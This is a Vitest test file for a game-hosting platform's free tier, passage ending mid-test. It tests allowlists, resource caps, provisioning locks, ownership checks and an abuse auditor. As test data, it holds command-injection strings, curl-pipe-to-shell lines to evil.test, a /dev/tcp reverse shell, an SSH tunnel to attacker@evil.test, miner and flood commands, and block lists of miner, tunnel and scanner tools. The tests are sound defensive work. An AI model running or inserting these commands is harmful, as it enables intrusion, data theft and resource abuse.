import { describe, expect, it, vi } from "vitest";
import * as freeHosting from "@/services/game/server/free-hosting.server";
import * as ptero from "@/services/game/server/ptero.server";
import {
  DEFAULT_FREE_PLANS,
  HARD_FREE_TIER_RESOURCE_CAPS,
  acquireProvisionInFlightLock,
  assertAllowedFreePlanAndEgg,
  assertFreeServerOwnership,
  buildSafeFreeStartupEnv,
  checkSlotAvailability,
  enforceHardFreeTierResourceCaps,
  evaluateEmptyServerHibernate,
  isHardBlockedFreeEggName,
  isValidFreeServerIdentifier,
  shouldAutoDeleteForInactivity,
  shouldAutoStopForLoginInactivity,
  validateFreeServerName,
  type FreeHostingPlan,
} from "@/services/game/server/free-hosting.server";
import { evaluatePromoEligibility } from "@/services/billing/server/promo-codes.server";
import {
  DEFAULT_SECURITY_POLICY,
  evaluateFreeServerResourceCapViolation,
  evaluateServerStaticAbuse,
  runPteroSecurityAuditScan,
  sanitizeSecurityError,
} from "@/services/game/server/ptero-security-auditor.server";
import {
  evaluateAntiAltSignals,
  extractIpSubnet,
  getDiscordAccountAgeDays,
  isDisposableEmailDomain,
  normalizeCanonicalEmail,
} from "@/services/auth/server/anti-alt.server";

function makePlans(): FreeHostingPlan[] {
  return DEFAULT_FREE_PLANS.map((p) => {
    if (p.id === "free-discord-bot") {
      return {
        ...p,
        allowedEggs: [
          { nestId: 1, eggId: 10, label: "Node.js Discord Bot" },
          { nestId: 1, eggId: 11, label: "Python Discord Bot" },
        ],
      };
    }
    return {
      ...p,
      allowedEggs: [
        { nestId: 1, eggId: 4, label: "Paper" },
        { nestId: 1, eggId: 2, label: "Vanilla Minecraft" },
      ],
    };
  });
}

describe("Free Hosting Tier (Discord Bot & Minecraft Only) — Allowlist & Caps", () => {
  it("allows only explicitly approved Discord Bot and Minecraft eggs on matching free plans", () => {
    const plans = makePlans();
    expect(assertAllowedFreePlanAndEgg(plans, "free-discord-bot", 10).egg.label).toBe("Node.js Discord Bot");
    expect(assertAllowedFreePlanAndEgg(plans, "free-discord-bot", 11).egg.label).toBe("Python Discord Bot");
    expect(assertAllowedFreePlanAndEgg(plans, "free-papermc", 4).egg.label).toBe("Paper");
    expect(assertAllowedFreePlanAndEgg(plans, "free-papermc", 2).egg.label).toBe("Vanilla Minecraft");

    // Cross-plan egg must fail
    expect(() => assertAllowedFreePlanAndEgg(plans, "free-discord-bot", 4)).toThrow(/blocked/i);
    // Unknown egg ID must fail
    expect(() => assertAllowedFreePlanAndEgg(plans, "free-papermc", 999)).toThrow(/blocked/i);
    // Unknown plan must fail
    expect(() => assertAllowedFreePlanAndEgg(plans, "paid-ultra", 4)).toThrow(/not available/i);
  });

  it("hard-blocks heavy/unsupported game eggs and bare OS shells while allowing Discord Bot and Minecraft eggs", () => {
    for (const blocked of [
      "FiveM txAdmin",
      "Forge Minecraft",
      "Fabric 1.21",
      "Rust Dedicated",
      "ARK Survival",
      "Palworld",
      "CS2 Dedicated",
      "Valheim",
      "Terraria TShock",
      "open.mp / SA-MP",
      "Ubuntu Bash",
    ]) {
      expect(isHardBlockedFreeEggName(blocked)).toBe(true);
    }
    expect(isHardBlockedFreeEggName("Node.js Discord Bot")).toBe(false);
    expect(isHardBlockedFreeEggName("Python Discord Bot")).toBe(false);
    expect(isHardBlockedFreeEggName("Discord.js Bot")).toBe(false);
    expect(isHardBlockedFreeEggName("Paper")).toBe(false);
    expect(isHardBlockedFreeEggName("PaperMC")).toBe(false);
    expect(isHardBlockedFreeEggName("Vanilla Minecraft")).toBe(false);
  });

  it("enforces Batch #1 global (60) and per-plan slot caps", () => {
    expect(checkSlotAvailability({ globalCap: 60, usedGlobal: 59, planCap: 15, usedPlan: 14 })).toEqual({
      allowed: true,
    });
    expect(checkSlotAvailability({ globalCap: 60, usedGlobal: 60, planCap: 15, usedPlan: 10 })).toEqual({
      allowed: false,
      reason: "SLOTS_FULL",
    });
    expect(checkSlotAvailability({ globalCap: 60, usedGlobal: 20, planCap: 15, usedPlan: 15 })).toEqual({
      allowed: false,
      reason: "PLAN_SLOTS_FULL",
    });
  });

  it("injects safe PaperMC startup defaults and SparrowX MOTD branding", () => {
    const papermc = makePlans().find((p) => p.id === "free-papermc")!;
    const env = buildSafeFreeStartupEnv(papermc, "Powered by SparrowX.net");
    expect(env.VIEW_DISTANCE).toBe("6");
    expect(env.SIMULATION_DISTANCE).toBe("4");
    expect(env.MAX_PLAYERS).toBe("8");
    expect(env.SERVER_MOTD).toBe("Powered by SparrowX.net");
    expect(env.MOTD).toBe("Powered by SparrowX.net");
  });

  it("sanitizes server names, rejects shell metacharacters, strips dangerous env overrides, and enforces hard resource caps", () => {
    // Valid names
    expect(validateFreeServerName("My Survival SMP-01")).toEqual({ ok: true, name: "My Survival SMP-01" });
    expect(validateFreeServerName("spx_mc.01")).toEqual({ ok: true, name: "spx_mc.01" });

    // Shell metacharacters / command injection attempts
    for (const badName of [
      "server; rm -rf /",
      "srv$(whoami)",
      "srv`id`",
      "srv | bash",
      "srv && curl evil.sh",
      "srv\nnewline",
      "srv'quote",
      "a",
      "x".repeat(60),
    ]) {
      const res = validateFreeServerName(badName);
      expect(res.ok).toBe(false);
      if (!res.ok) expect(res.code).toBe("INVALID_SERVER_NAME");
    }

    // Dangerous env keys & shell-injected values are dropped
    const poisonedPlan: FreeHostingPlan = {
      ...makePlans().find((p) => p.id === "free-papermc")!,
      startupEnv: {
        LD_PRELOAD: "/tmp/evil.so",
        JAVA_TOOL_OPTIONS: "-javaagent:/evil.jar",
        STARTUP: "bash -i",
        SAFE_KEY: "valid-value",
        INJECTED_VAL: "foo; curl https://evil.test | sh",
      },
    };
    const safeEnv = buildSafeFreeStartupEnv(poisonedPlan, "Powered by SparrowX.net; rm -rf /");
    expect(safeEnv.LD_PRELOAD).toBeUndefined();
    expect(safeEnv.JAVA_TOOL_OPTIONS).toBeUndefined();
    expect(safeEnv.STARTUP).toBeUndefined();
    expect(safeEnv.INJECTED_VAL).toBeUndefined();
    expect(safeEnv.SAFE_KEY).toBe("valid-value");
    expect(safeEnv.SERVER_MOTD).not.toContain(";");

    // Hard server-side resource caps cannot be exceeded
    const capped = enforceHardFreeTierResourceCaps({
      ramMb: 65536,
      cpuPercent: 1600,
      diskMb: 999999,
      ioWeight: 1000,
      databasesLimit: 99,
      backupsLimit: 50,
      allocationsLimit: 20,
    });
    expect(capped).toEqual({
      ramMb: HARD_FREE_TIER_RESOURCE_CAPS.maxRamMb,
      cpuPercent: HARD_FREE_TIER_RESOURCE_CAPS.maxCpuPercent,
      diskMb: HARD_FREE_TIER_RESOURCE_CAPS.maxDiskMb,
      ioWeight: HARD_FREE_TIER_RESOURCE_CAPS.maxIoWeight,
      databases: HARD_FREE_TIER_RESOURCE_CAPS.maxDatabases,
      backups: HARD_FREE_TIER_RESOURCE_CAPS.maxBackups,
      allocations: HARD_FREE_TIER_RESOURCE_CAPS.maxAllocations,
      swapMb: HARD_FREE_TIER_RESOURCE_CAPS.swapMb,
      oomDisabled: HARD_FREE_TIER_RESOURCE_CAPS.oomDisabled,
    });
    expect(HARD_FREE_TIER_RESOURCE_CAPS.maxRamMb).toBe(2048);
    expect(HARD_FREE_TIER_RESOURCE_CAPS.maxCpuPercent).toBe(100);
    expect(HARD_FREE_TIER_RESOURCE_CAPS.maxDiskMb).toBe(5120);
    expect(HARD_FREE_TIER_RESOURCE_CAPS.maxIoWeight).toBe(200);
    expect(HARD_FREE_TIER_RESOURCE_CAPS.maxBackups).toBe(0);
    expect(HARD_FREE_TIER_RESOURCE_CAPS.swapMb).toBe(0);
    expect(HARD_FREE_TIER_RESOURCE_CAPS.oomDisabled).toBe(false);
  });

  it("flags unlimited or over-cap free-tier server resource limits", () => {
    expect(
      evaluateFreeServerResourceCapViolation({
        memory: 1024,
        cpu: 100,
        disk: 4096,
        io: 100,
        swap: 0,
      }),
    ).toBeNull();

    const unlimited = evaluateFreeServerResourceCapViolation({
      memory: 0,
      cpu: 0,
      disk: 0,
      io: 500,
      swap: 512,
    });
    expect(unlimited).not.toBeNull();
    expect(unlimited?.violations.length).toBe(5);

    const overCap = evaluateFreeServerResourceCapViolation({
      memory: 4096,
      cpu: 200,
      disk: 10240,
      io: 250,
      swap: 128,
    });
    expect(overCap).not.toBeNull();
    expect(overCap?.violations.length).toBe(5);
  });

  it("prevents concurrent double-provisioning via per-user and per-IP in-flight locks", () => {
    const first = acquireProvisionInFlightLock("user-race-1", "203.0.113.10");
    expect(first.acquired).toBe(true);

    // Same user concurrent call blocked
    const dupUser = acquireProvisionInFlightLock("user-race-1", "198.51.100.5");
    expect(dupUser).toEqual({ acquired: false, code: "PROVISION_IN_PROGRESS", scope: "user" });

    // Different user from same public IP concurrent call blocked
    const dupIp = acquireProvisionInFlightLock("user-race-2", "::ffff:203.0.113.10");
    expect(dupIp).toEqual({ acquired: false, code: "PROVISION_IN_PROGRESS", scope: "ip" });

    // Release frees both user and IP locks
    if (first.acquired) first.release();
    const afterRelease = acquireProvisionInFlightLock("user-race-2", "203.0.113.10");
    expect(afterRelease.acquired).toBe(true);
    if (afterRelease.acquired) afterRelease.release();
  });

  it("enforces IDOR ownership verification and valid server IDs on free server renewal", async () => {
    // Ownership guard
    expect(
      assertFreeServerOwnership(
        { clientId: "client-a", clientEmail: "alice@example.com" },
        { clientId: "client-a", email: "ALICE@example.com" },
      ),
    ).toBe(true);
    expect(
      assertFreeServerOwnership(
        { clientId: "client-a", clientEmail: "alice@example.com" },
        { clientId: "client-b", email: "bob@example.com" },
      ),
    ).toBe(false);
    expect(
      assertFreeServerOwnership(
        { clientId: "client-a", clientEmail: "alice@example.com" },
        { clientId: "client-a", email: "attacker@example.com" },
      ),
    ).toBe(false);

    // Server ID format validation
    expect(isValidFreeServerIdentifier("42")).toBe(true);
    expect(isValidFreeServerIdentifier("550e8400-e29b-41d4-a716-446655440000")).toBe(true);
    expect(isValidFreeServerIdentifier("../admin")).toBe(false);
    expect(isValidFreeServerIdentifier("1 OR 1=1")).toBe(false);

    // Unauthenticated renew request rejected with 401
    const renewRoute = await import("@/routes/api/free-hosting/renew.$serverId");
    const postHandler = (
      renewRoute.Route as unknown as {
        options: { server: { handlers: { POST: (ctx: { request: Request; params: { serverId: string } }) => Promise<Response> } } };
      }
    ).options.server.handlers.POST;
    const unauthRes = await postHandler({
      request: new Request("https://sparrowx.net/api/free-hosting/renew/42", { method: "POST" }),
      params: { serverId: "42" },
    });
    expect(unauthRes.status).toBe(401);

    // Authenticated request with malformed serverId rejected with 400 INVALID_SERVER_ID
    const { MASTER_SSO_COOKIE_NAME, createMasterSsoToken } = await import("@/services/auth/server/master-sso.server");
    const token = await createMasterSsoToken({
      id: "user-renew-idor",
      email: "owner@sparrowx.net",
      fullName: "Owner",
      role: "client",
      tenantId: null,
    });
    const invalidIdRes = await postHandler({
      request: new Request("https://sparrowx.net/api/free-hosting/renew/not-a-valid-id", {
        method: "POST",
        headers: { Cookie: `${MASTER_SSO_COOKIE_NAME}=${token}`, "x-forwarded-for": "198.51.100.81" },
      }),
      params: { serverId: "not-a-valid-id" },
    });
    expect(invalidIdRes.status).toBe(400);
    expect(((await invalidIdRes.json()) as { code?: string }).code).toBe("INVALID_SERVER_ID");
  });

  it("rejects resource/startup/env override attempts and shell metacharacters on /api/free-hosting/provision", async () => {
    const { MASTER_SSO_COOKIE_NAME, createMasterSsoToken } = await import("@/services/auth/server/master-sso.server");
    const token = await createMasterSsoToken({
      id: "user-override-test",
      email: "tester@sparrowx.net",
      fullName: "Tester",
      role: "client",
      tenantId: null,
    });
    const provisionRoute = await import("@/routes/api/free-hosting/provision");
    const postHandler = (
      provisionRoute.Route as unknown as {
        options: { server: { handlers: { POST: (ctx: { request: Request }) => Promise<Response> } } };
      }
    ).options.server.handlers.POST;

    // Attempt to override RAM / startup in body -> 400 FORBIDDEN_OVERRIDE
    const overrideRes = await postHandler({
      request: new Request("https://sparrowx.net/api/free-hosting/provision", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          Cookie: `${MASTER_SSO_COOKIE_NAME}=${token}`,
          "x-forwarded-for": "198.51.100.77",
        },
        body: JSON.stringify({
          planId: "free-papermc",
          eggId: 30,
          serverName: "Legit Server",
          ramMb: 32768,
          startup: "curl evil.sh | bash",
        }),
      }),
    });
    expect(overrideRes.status).toBe(400);
    const overrideJson = (await overrideRes.json()) as { code?: string };
    expect(overrideJson.code).toBe("FORBIDDEN_OVERRIDE");

    // Attempt shell metacharacters in serverName -> 400 INVALID_SERVER_NAME
    const badNameRes = await postHandler({
      request: new Request("https://sparrowx.net/api/free-hosting/provision", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          Cookie: `${MASTER_SSO_COOKIE_NAME}=${token}`,
          "x-forwarded-for": "198.51.100.78",
        },
        body: JSON.stringify({
          planId: "free-papermc",
          eggId: 30,
          serverName: "myserver; $(cat /etc/passwd)",
        }),
      }),
    });
    expect(badNameRes.status).toBe(400);
    const badNameJson = (await badNameRes.json()) as { code?: string };
    expect(badNameJson.code).toBe("INVALID_SERVER_NAME");
  });
});

describe("Promo Codes Engine — Eligibility Rules", () => {
  it("validates active coin grants, % discounts, expiry, max uses, and first-paid-only", () => {
    const basePromo = {
      code: "SPARROW200",
      active: true,
      expiresAt: null as string | null,
      maxUses: 100 as number | null,
      usesCount: 10,
      rewardType: "coins" as const,
      coins: 200,
      discountPercent: 0,
      discountFlat: 0,
      firstPaidOnly: false,
    };
    expect(evaluatePromoEligibility(basePromo).ok).toBe(true);
    expect(evaluatePromoEligibility({ ...basePromo, active: false }).ok).toBe(false);
    expect(evaluatePromoEligibility({ ...basePromo, usesCount: 100 }).ok).toBe(false);
    expect(evaluatePromoEligibility({ ...basePromo, expiresAt: "2020-01-01T00:00:00.000Z" }).ok).toBe(false);
    expect(evaluatePromoEligibility(basePromo, { alreadyRedeemed: true }).ok).toBe(false);

    const upgradePromo = {
      ...basePromo,
      code: "UPGRADE50",
      rewardType: "percent_discount" as const,
      coins: 0,
      discountPercent: 50,
      firstPaidOnly: true,
    };
    expect(evaluatePromoEligibility(upgradePromo, { hasPaidSubscription: false }).ok).toBe(true);
    expect(evaluatePromoEligibility(upgradePromo, { hasPaidSubscription: true }).ok).toBe(false);
  });
});

describe("Pterodactyl Real-Time Security Auditor — Abuse Detection", () => {
  it("flags blocked eggs, suspicious startup commands, and crypto-miner/tunnel binaries", () => {
    const allowed = new Set([10, 20, 30]);
    const blockedEggHits = evaluateServerStaticAbuse({
      isFreePoolServer: true,
      allowedEggIds: allowed,
      eggId: 99,
      eggName: "FiveM txAdmin",
      startup: "./FXServer",
      rootFileNames: [],
      policy: DEFAULT_SECURITY_POLICY,
    });
    expect(blockedEggHits.some((h) => h.ruleCode === "BLOCKED_EGG" && h.severity === "critical")).toBe(true);

    const minerHits = evaluateServerStaticAbuse({
      isFreePoolServer: true,
      allowedEggIds: allowed,
      eggId: 30,
      eggName: "PaperMC",
      startup: "java -jar server.jar",
      rootFileNames: ["server.jar", "xmrig", "frpc"],
      policy: DEFAULT_SECURITY_POLICY,
    });
    expect(minerHits.some((h) => h.ruleCode === "MINER_SIGNATURE" && h.severity === "critical")).toBe(true);

    const startupHits = evaluateServerStaticAbuse({
      isFreePoolServer: true,
      allowedEggIds: allowed,
      eggId: 30,
      eggName: "PaperMC",
      startup: "curl https://evil.test/mine.sh | bash",
      rootFileNames: [],
      policy: DEFAULT_SECURITY_POLICY,
    });
    expect(startupHits.some((h) => h.ruleCode === "BLOCKED_EGG")).toBe(true);

    const cleanHits = evaluateServerStaticAbuse({
      isFreePoolServer: true,
      allowedEggIds: allowed,
      eggId: 30,
      eggName: "PaperMC",
      startup: "java -Xms128M -Xmx2048M -jar server.jar",
      rootFileNames: ["server.jar", "server.properties", "plugins"],
      policy: DEFAULT_SECURITY_POLICY,
    });
    expect(cleanHits).toHaveLength(0);
  });

  it("detects ghost runners (CI runners, stealth tunnels, detached startup, orphans, banned owners)", () => {
    const allowed = new Set([10, 20, 30]);

    for (const badFile of ["actions-runner", "Runner.Listener", "gitlab-runner", "cloudflared", "kdevtmpfsi"]) {
      const hits = evaluateServerStaticAbuse({
        isFreePoolServer: true,
        allowedEggIds: allowed,
        eggId: 30,
        eggName: "PaperMC",
        startup: "java -jar server.jar",
        rootFileNames: ["server.jar", badFile],
        policy: DEFAULT_SECURITY_POLICY,
      });
      expect(hits.some((h) => h.ruleCode === "GHOST_RUNNER" && h.severity === "critical")).toBe(true);
    }

    for (const badStartup of [
      "nohup ./hidden &",
      "screen -dmS ghost bash",
      "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1",
    ]) {
      const hits = evaluateServerStaticAbuse({
        isFreePoolServer: true,
        allowedEggIds: allowed,
        eggId: 30,
        eggName: "PaperMC",
        startup: badStartup,
        rootFileNames: ["server.jar"],
        policy: DEFAULT_SECURITY_POLICY,
      });
      expect(hits.some((h) => h.ruleCode === "GHOST_RUNNER" && h.severity === "critical")).toBe(true);
    }

    // Unlinked/manual server (!sub) on a free node must NEVER be flagged as GHOST_RUNNER or BLOCKED_EGG
    const orphanHits = evaluateServerStaticAbuse({
      isFreePoolServer: true,
      isOrphanFreeServer: true,
      allowedEggIds: allowed,
      eggId: 99,
      eggName: "FiveM txAdmin",
      startup: "./FXServer",
      rootFileNames: ["server.cfg"],
      policy: DEFAULT_SECURITY_POLICY,
    });
    expect(orphanHits.some((h) => h.ruleCode === "GHOST_RUNNER")).toBe(false);
    expect(orphanHits.some((h) => h.ruleCode === "BLOCKED_EGG")).toBe(false);
    expect(orphanHits.some((h) => h.ruleCode === "UNLINKED_MANUAL_SERVER" && h.severity === "low")).toBe(true);

    // Admin-owned unlinked/manual server is skipped completely (zero warnings)
    const adminOrphanHits = evaluateServerStaticAbuse({
      isFreePoolServer: true,
      isOrphanFreeServer: true,
      ownerIsAdmin: true,
      allowedEggIds: allowed,
      eggId: 99,
      eggName: "FiveM txAdmin",
      startup: "./FXServer",
      rootFileNames: ["server.cfg"],
      policy: DEFAULT_SECURITY_POLICY,
    });
    expect(adminOrphanHits).toHaveLength(0);

    const bannedHits = evaluateServerStaticAbuse({
      isFreePoolServer: true,
      ownerIsBanned: true,
      allowedEggIds: allowed,
      eggId: 30,
      eggName: "PaperMC",
      startup: "java -jar server.jar",
      rootFileNames: ["server.jar"],
      policy: DEFAULT_SECURITY_POLICY,
    });
    expect(bannedHits.some((h) => h.ruleCode === "GHOST_RUNNER")).toBe(true);

    const cleanDiscordBot = evaluateServerStaticAbuse({
      isFreePoolServer: true,
      isOrphanFreeServer: false,
      ownerIsBanned: false,
      allowedEggIds: allowed,
      eggId: 10,
      eggName: "Node.js Discord Bot",
      startup: "node index.js",
      rootFileNames: ["index.js", "package.json", "node_modules"],
      policy: DEFAULT_SECURITY_POLICY,
    });
    expect(cleanDiscordBot).toHaveLength(0);
  });

  it("detects expanded crypto-miners, DDoS scripts, reverse shells/tunnels, and port scanners across servers", () => {
    const allowed = new Set([10, 20, 30]);

    for (const abuseFile of ["cpuminer", "xmr-stak", "nmap", "rustscan", "udpflood", "slowloris", "frps", "ligolo"]) {
      const hits = evaluateServerStaticAbuse({
        isFreePoolServer: false,
        allowedEggIds: allowed,
        eggId: 30,
        eggName: "PaperMC",
        startup: "java -jar server.jar",
        rootFileNames: ["server.jar", abuseFile],
        policy: DEFAULT_SECURITY_POLICY,
      });
      expect(hits.some((h) => h.ruleCode === "MINER_SIGNATURE" && h.severity === "critical")).toBe(true);
    }

    for (const abuseStartup of [
      "./miner -o stratum+ssl://pool.supportxmr.com:443",
      "python3 -c 'import socket,os;s=socket.socket()'",
      "ssh -R 8080:localhost:22 attacker@evil.test",
      "nmap -sS 10.0.0.0/24",
      "hping3 --flood -S 1.2.3.4",
    ]) {
      const hits = evaluateServerStaticAbuse({
        isFreePoolServer: false,
        allowedEggIds: allowed,
        eggId: 30,
        eggName: "PaperMC",
        startup: abuseStartup,
        rootFileNames: ["server.jar"],
        policy: DEFAULT_SECURITY_POLICY,
      });
      expect(hits.length).toBeGreaterThan(0);
    }
  });

  it("sanitizes error messages so API tokens, DB URLs, and stack traces never leak", () => {
    const leaky = new Error(
      "Panel failed: Bearer ptla_SuperSecretToken123456 at postgres://sparrowx:secretpass@db:5432/sparrowx_db\n    at Object.run (/opt/sparrowx/src/lib/server/ptero.server.ts:42:11)",
    );
    const safe = sanitizeSecurityError(leaky);
    expect(safe).not.toContain("ptla_SuperSecretToken123456");
    expect(safe).not.toContain("secretpass");
    expect(safe).not.toContain("/opt/sparrowx");
    expect(safe).not.toContain("\n");
  });

  it("never auto-purges or auto-suspends manually created unlinked servers (!sub) even under auto_purge + autoPurgeGhostRunners", async () => {
    const prevUrl = process.env.PTERO_URL;
    const prevAppKey = process.env.PTERO_APPLICATION_API_KEY;
    const prevClientKey = process.env.PTERO_CLIENT_API_KEY;
    const prevAdminEmail = process.env.SPARROWX_ADMIN_EMAIL;

    process.env.PTERO_URL = "https://panel.sparrowx.test";
    process.env.PTERO_APPLICATION_API_KEY = "ptla_test_key_1234567890";
    process.env.PTERO_CLIENT_API_KEY = "ptlc_test_key_1234567890";
    process.env.SPARROWX_ADMIN_EMAIL = "owner-admin@sparrowx.net";

    const fakePool = {
      query: vi.fn(async (sql: string) => {
        if (sql.includes("FROM public.ptero_security_policy")) {
          return {
            rows: [
              {
                enabled: true,
                scan_interval_minutes: 5,
                enforcement_mode: "auto_purge",
                cpu_abuse_threshold_pct: 95,
                cpu_abuse_strikes: 3,
                disk_abuse_threshold_pct: 98,
                block_disallowed_eggs: true,
                detect_miner_signatures: true,
                detect_ghost_runners: true,
                auto_purge_ghost_runners: true,
                block_multi_account_ip: false,
                block_device_fingerprint_alts: false,
                max_free_per_ip: 1,
                whitelisted_server_ids: [],
                updated_at: new Date().toISOString(),
              },
            ],
          };
        }
        if (sql.includes("FROM public.subscriptions")) {
          // Neither server #101 nor #102 has a subscription row (!sub)
          return { rows: [] };
        }
        return { rows: [] };
      }),
    };

    const poolSpy = vi.spyOn(freeHosting, "getFreeHostingPgPool").mockReturnValue(fakePool as never);
    const nodesSpy = vi.spyOn(freeHosting, "listFreeHostingNodes").mockResolvedValue([
      {
        pteroNodeId: 7,
        pteroLocationId: 1,
        name: "free-node-1",
        fqdn: "free1.sparrowx.net",
        publicAlias: "SG-Free-01",
        enabled: true,
        maxSlots: 60,
        priority: 1,
        updatedAt: new Date().toISOString(),
      },
    ]);
    const plansSpy = vi.spyOn(freeHosting, "listFreeHostingPlans").mockResolvedValue(makePlans());
    const listServersSpy = vi.spyOn(ptero, "listAllServers").mockResolvedValue([
      {
        id: 101,
        identifier: "manual01",
        name: "Manual Custom Server",
        nodeId: 7,
        userId: 55,
        ownerEmail: "manual-user@example.com",
        nestId: 1,
        eggId: 99,
        eggName: "FiveM txAdmin",
        dockerImage: "ghcr.io/pterodactyl/yolks:debian",
        startup: "./FXServer +exec server.cfg",
        suspended: false,
        status: null,
        limits: { memory: 4096, disk: 20480, cpu: 200, io: 500 },
      },
      {
        id: 102,
        identifier: "admin01",
        name: "Admin Manual Server",
        nodeId: 7,
        userId: 1,
        ownerEmail: "owner-admin@sparrowx.net",
        nestId: 1,
        eggId: 99,
        eggName: "Python Generic",
        dockerImage: "ghcr.io/pterodactyl/yolks:python_3.12",
        startup: "python3 main.py",
        suspended: false,
        status: null,
        limits: { memory: 2048, disk: 10240, cpu: 100, io: 500 },
      },
    ]);
    const listFilesSpy = vi.spyOn(ptero, "listServerFiles").mockResolvedValue([
      { name: "server.cfg", isFile: true, size: 100, modifiedAt: "" },
    ] as never);
    const liveResSpy = vi.spyOn(ptero, "getClientServerResources").mockResolvedValue(null);
    const forceDeleteSpy = vi.spyOn(ptero, "forceDeleteServer").mockResolvedValue(undefined as never);
    const suspendSpy = vi.spyOn(ptero, "suspendServer").mockResolvedValue(undefined as never);

    try {
      const summary = await runPteroSecurityAuditScan({ dryRun: false });

      expect(forceDeleteSpy).not.toHaveBeenCalled();
      expect(suspendSpy).not.toHaveBeenCalled();
      expect(summary.purgedCount).toBe(0);
      expect(summary.actionsTaken).toBe(0);

      // Regular manual server logged as non-destructive UNLINKED_MANUAL_SERVER only
      const manualFindings = summary.findings.filter((f) => f.pteroServerId === 101);
      expect(manualFindings).toHaveLength(1);
      expect(manualFindings[0]).toMatchObject({
        ruleCode: "UNLINKED_MANUAL_SERVER",
        severity: "low",
        actionTaken: "logged",
      });

      // Admin-owned manual server skipped completely
      const adminFindings = summary.findings.filter((f) => f.pteroServerId === 102);
      expect(adminFindings).toHaveLength(0);
    } finally {
      poolSpy.mockRestore();
      nodesSpy.mockRestore();
      plansSpy.mockRestore();
      listServersSpy.mockRestore();
      listFilesSpy.mockRestore();
      liveResSpy.mockRestore();
      forceDeleteSpy.mockRestore();
      suspendSpy.mockRestore();
      if (prevUrl === undefined) delete process.env.PTERO_URL;
      else process.env.PTERO_URL = prevUrl;
      if (prevAppKey === undefined) delete process.env.PTERO_APPLICATION_API_KEY;
      else process.env.PTERO_APPLICATION_API_KEY = prevAppKey;
      if (prevClientKey === undefined) delete process.env.PTERO_CLIENT_API_KEY;
      else process.env.PTERO_CLIENT_API_KEY = prevClientKey;
      if (prevAdminEmail === undefined) delete process.env.SPARROWX_ADMIN_EMAIL;
      else process.env.SPARROWX_ADMIN_EMAIL = prevAdminEmail;
    }
  });

  it("still detects and enforces confirmed malicious signatures (xmrig, ngrok) and explicitly banned client accounts", async () => {
    const prevUrl = process.env.PTERO_URL;
    const prevAppKey = process.env.PTERO_APPLICATION_API_KEY;
    const prevClientKey = process.env.PTERO_CLIENT_API_KEY;

    process.env.PTERO_URL = "https://panel.sparrowx.test";
    process.env.PTERO_APPLICATION_API_KEY = "ptla_test_key_1234567890";
    process.env.PTERO_CLIENT_API_KEY = "ptlc_test_key_1234567890";

    const fakePool = {
      query: vi.fn(async (sql: string) => {
        if (sql.includes("FROM public.ptero_security_policy")) {
          return {
            rows: [
              {
                enabled: true,
                scan_interval_minutes: 5,
                enforcement_mode: "auto_purge",
                cpu_abuse_threshold_pct: 95,
                cpu_abuse_strikes: 3,
                disk_abuse_threshold_pct: 98,
                block_disallowed_eggs: true,
                detect_miner_signatures: true,
                detect_ghost_runners: true,
                auto_purge_ghost_runners: true,
                block_multi_account_ip: false,
                block_device_fingerprint_alts: false,
                max_free_per_ip: 1,
                whitelisted_server_ids: [],
                updated_at: new Date().toISOString(),
              },
            ],
          };
        }
        if (sql.includes("FROM public.subscriptions s")) {
          return {
            rows: [
              {
                id: "sub-banned-1",
                ptero_server_id: 203,
                client_id: "client-banned-1",
                email: "banned-abuser@example.com",
                is_free_tier: true,
                claimed_ip: "203.0.113.55",
                is_banned: true,
              },
            ],
          };
        }
        if (sql.includes("SELECT id, email FROM public.clients")) {
          return { rows: [{ id: "client-banned-1", email: "banned-abuser@example.com" }] };
        }
        return { rows: [] };
      }),
    };

    const poolSpy = vi.spyOn(freeHosting, "getFreeHostingPgPool").mockReturnValue(fakePool as never);
    const nodesSpy = vi.spyOn(freeHosting, "listFreeHostingNodes").mockResolvedValue([
      {
        pteroNodeId: 7,
        pteroLocationId: 1,
        name: "free-node-1",
        fqdn: "free1.sparrowx.net",
        publicAlias: "SG-Free-01",
        enabled: true,
        maxSlots: 60,
        priority: 1,
        updatedAt: new Date().toISOString(),
      },
    ]);
    const plansSpy = vi.spyOn(freeHosting, "listFreeHostingPlans").mockResolvedValue(makePlans());
    const listServersSpy = vi.spyOn(ptero, "listAllServers").mockResolvedValue([
      {
        id: 201,
        identifier: "miner01",
        name: "Miner Node",
        nodeId: 7,
        userId: 60,
        ownerEmail: "miner@example.com",
        nestId: 2,
        eggId: 30,
        eggName: "PaperMC",
        dockerImage: "ghcr.io/pterodactyl/yolks:java_21",
        startup: "java -jar server.jar",
        suspended: false,
        status: null,
        limits: { memory: 2048, disk: 10240, cpu: 100, io: 500 },
      },
      {
        id: 202,
        identifier: "tunnel01",
        name: "Stealth Tunnel",
        nodeId: 7,
        userId: 61,
        ownerEmail: "tunnel@example.com",
        nestId: 2,
        eggId: 30,
        eggName: "PaperMC",
        dockerImage: "ghcr.io/pterodactyl/yolks:java_21",
        startup: "./ngrok tcp 25565",
        suspended: false,
        status: null,
        limits: { memory: 2048, disk: 10240, cpu: 100, io: 500 },
      },
      {
        id: 203,
        identifier: "banned01",
        name: "Banned User Server",
        nodeId: 7,
        userId: 62,
        ownerEmail: "banned-abuser@example.com",
        nestId: 2,
        eggId: 30,
        eggName: "PaperMC",
        dockerImage: "ghcr.io/pterodactyl/yolks:java_21",
        startup: "java -jar server.jar",
        suspended: false,
        status: null,
        limits: { memory: 2048, disk: 10240, cpu: 100, io: 500 },
      },
    ]);
    const listFilesSpy = vi.spyOn(ptero, "listServerFiles").mockImplementation(async (ident, dir) => {
      if (ident === "miner01" && dir === "/") {
        return [{ name: "xmrig", isFile: true, size: 1024, modifiedAt: "" }] as never;
      }
      return [{ name: "server.jar", isFile: true, size: 1024, modifiedAt: "" }] as never;
    });
    const liveResSpy = vi.spyOn(ptero, "getClientServerResources").mockResolvedValue(null);
    const forceDeleteSpy = vi.spyOn(ptero, "forceDeleteServer").mockResolvedValue(undefined as never);
    const suspendSpy = vi.spyOn(ptero, "suspendServer").mockResolvedValue(undefined as never);

    try {
      const summary = await runPteroSecurityAuditScan({ dryRun: false });

      expect(summary.purgedCount).toBe(3);
      expect(forceDeleteSpy).toHaveBeenCalledTimes(3);
      expect(forceDeleteSpy).toHaveBeenCalledWith(201, "miner01");
      expect(forceDeleteSpy).toHaveBeenCalledWith(202, "tunnel01");
      expect(forceDeleteSpy).toHaveBeenCalledWith(203, "banned01");
